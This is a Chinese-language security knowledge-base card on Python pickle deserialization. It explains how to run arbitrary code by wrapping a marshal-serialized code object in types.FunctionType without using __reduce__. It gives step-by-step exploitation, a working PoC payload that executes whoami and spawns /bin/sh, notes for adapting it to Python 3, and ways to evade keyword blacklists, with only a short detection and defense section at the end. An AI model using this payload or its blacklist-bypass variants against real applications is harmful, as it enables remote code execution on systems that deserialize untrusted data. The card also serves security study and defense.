---
id: web-python-deserialization-pickle-marshal-functiontype-code-exec
title: pickle 内嵌 marshal 序列化 code 对象 + types.FunctionType：不依赖 __reduce__ 的任意代码执行
type: scenario
domain: web
path: web/python/deserialization
technique: pickle-marshal-functiontype-code-exec
aliases:
- pickle marshal FunctionType
- marshal.loads code object
- types.FunctionType 动态匿名函数
- pickle 执行 code 对象
- python 反序列化 marshal
tags:
- python
- pickle
- marshal
- deserialization
- functiontype
- code-object
- rce
cve: []
severity: high
confidence: medium
status: verified
created: '2026-11-15'
updated: '2026-11-15'
verification:
  verified_by: verifier-V833
  verified_at: '2026-11-15T22:36:59+08:00'
  notes: 已对照原文与 10 图核对：模板 ctypes 模块名笔误已按原文文字与语义修正为 types.FunctionType（ctypes 不导出 FunctionType），并标注 Py2 func_code/__builtin__ 与 Py3 __code__/builtins 差异；PVM 栈序（b64decode→marshal.loads→globals→FunctionType→调用）与原文模板一致，img/08 为 marshal+FunctionType payload 实打成功；dedup 最高候选 pickle-codetype-function-hijack 为 CodeType 替换既有函数 __code__，与本卡新建匿名函数不同链，无 dup-scan pair；原文未声明受影响版本，不设 affected_versions；PoC 未本机复跑。
---

## 一句话结论

`pickle` 无法直接序列化 code 对象，但可把函数编译后的 code 对象交给 `marshal.dumps` 编码、base64 塞进 pickle 的 PVM 字节流，再用 `types.FunctionType(marshal.loads(...), globals(), '')()` 在反序列化栈机上重建并调用匿名函数，从而在不用 `__reduce__` 的情况下执行任意 Python 代码（原文环境为 Python 2，Python 3 需把 `func_code` 换成 `__code__`、`__builtin__` 换成 `builtins`）。

## 原理

- pickle 的可执行原语是 `GLOBAL`（按名字取模块属性）与 `REDUCE`（调用 callable 并传参）；`__reduce__` 只能返回“callable + 参数”，无法直接表达“先解码出 code 对象，再把它变成函数并调用”的两步组合。
- `marshal` 模块专门序列化 code 对象（`marshal.dumps(func.func_code)`），但 `marshal.loads` 只是把字节还原成 code 对象本身，单独不会执行；需要 `types.FunctionType(code, globals_dict, name)` 把 code 包装成函数对象，再对函数对象做一次无参调用。
- pickle 的 PVM 允许手写这一组合：`GLOBAL marshal loads` + `GLOBAL base64 b64decode` + `REDUCE` 得到 code 对象；`GLOBAL __builtin__ globals` + `REDUCE` 取当前全局命名空间；`GLOBAL types FunctionType` + `REDUCE` 构造匿名函数；最后压入空元组再 `REDUCE` 调用该函数。
- 因为最终执行的是 code 对象里的字节码，函数体可以是任意 Python 语句（如 `import os; os.system(...)`），且 pickle 载荷本身只出现 `marshal`、`base64`、`globals`、`FunctionType` 等名字，能绕开只针对 `os`/`system`/`eval`/`exec` 关键字的黑名单。
- 原文模板把模块名写成 `ctypes`，但 `ctypes` 并不导出 `FunctionType`，应使用 `types.FunctionType`；`foo.func_code` 为 Python 2 写法，Python 3 中为 `foo.__code__`，且 `__builtin__` 模块名为 `builtins`。

## 触发条件

- 应用对攻击者可控数据调用 `pickle.loads`，且没有 `find_class` 允许列表（`marshal`/`types`/`base64` 可被导入）。
- 关键字黑名单未拦截 `marshal`、`FunctionType`、`globals`、`base64` 等构造链词汇。
- 目标 Python 版本与载荷匹配（Python 2 用 `func_code`/`__builtin__`，Python 3 用 `__code__`/`builtins`）。

## 利用步骤

1. 本地定义等价恶意函数（如 `def foo(): import os; os.system('id')`），取 `foo.func_code`（Py2）或 `foo.__code__`（Py3）。
2. `base64.b64encode(marshal.dumps(code))` 得到编码串。
3. 按模板拼出 protocol 0 pickle：`GLOBAL types FunctionType`、`GLOBAL marshal loads`、`GLOBAL base64 b64decode`、`GLOBAL __builtin__/builtins globals`，执行两次 REDUCE 构造函数并调用。
4. 把字节流提交给目标的 `pickle.loads` 入口，反序列化阶段即执行函数体。
5. 若被关键字过滤，可替换 `marshal` 为 `_marshal`、或用 `getattr` 动态取属性；Python 3 下注意 pickle 以 bytes 提交。

## PoC

原文模板（Python 2，已按 `types.FunctionType` 修正模块名）：

```python
import base64
import pickle
import marshal
import types

def foo():
    import os
    os.system('whoami;/bin/sh')

shell = """types
FunctionType
(cmarshal
loads
(cbase64
b64decode
(S'%s'
tRtRc__builtin__
globals
(tRS''
tR(tR.""" % base64.b64encode(marshal.dumps(foo.func_code))

pickle.loads(shell)
```

Python 3 适配要点：`foo.__code__`、`cbuiltins`（模块名 `builtins`）、`marshal.dumps(foo.__code__)`，其余栈序不变；本地验证时可用 `print` 代替命令执行。

## 变体与关联

- 变体：用 `builtins.eval`/`builtins.exec` + `compile` 直接执行源码字符串，无需 marshal，但关键字更易被黑名单拦截。
- 变体：把 marshal 数据先 `zlib`/`bz2` 压缩再 base64，规避长度与特征匹配。
- 关联：`web-python-deserialization-pker-opcode-primitives`（GLOBAL/REDUCE 栈机原语）；`web-python-deserialization-pickle-codetype-function-hijack`（CodeType 替换既有函数 `__code__`，与本卡的“新建并调用匿名函数”不同）。
- 边界：`marshal` 不保证跨 Python 版本兼容，code 对象格式随版本变化；受限 Unpickler 禁止 `marshal`/`types` 时失效。

## 检测与防御

- 检测：pickle 流量/文件中出现 `marshal`、`FunctionType`、`globals`、`base64` 组合的 GLOBAL 名称；反序列化后异常的函数对象构建与命令执行行为。
- 防御：不使用 pickle 处理不可信输入，改用 JSON 等数据格式；必须使用时用 `find_class` 允许列表的受限 Unpickler，并禁止 `marshal`/`types`/`builtins` 等；对反序列化入口做签名与长度/类型校验。
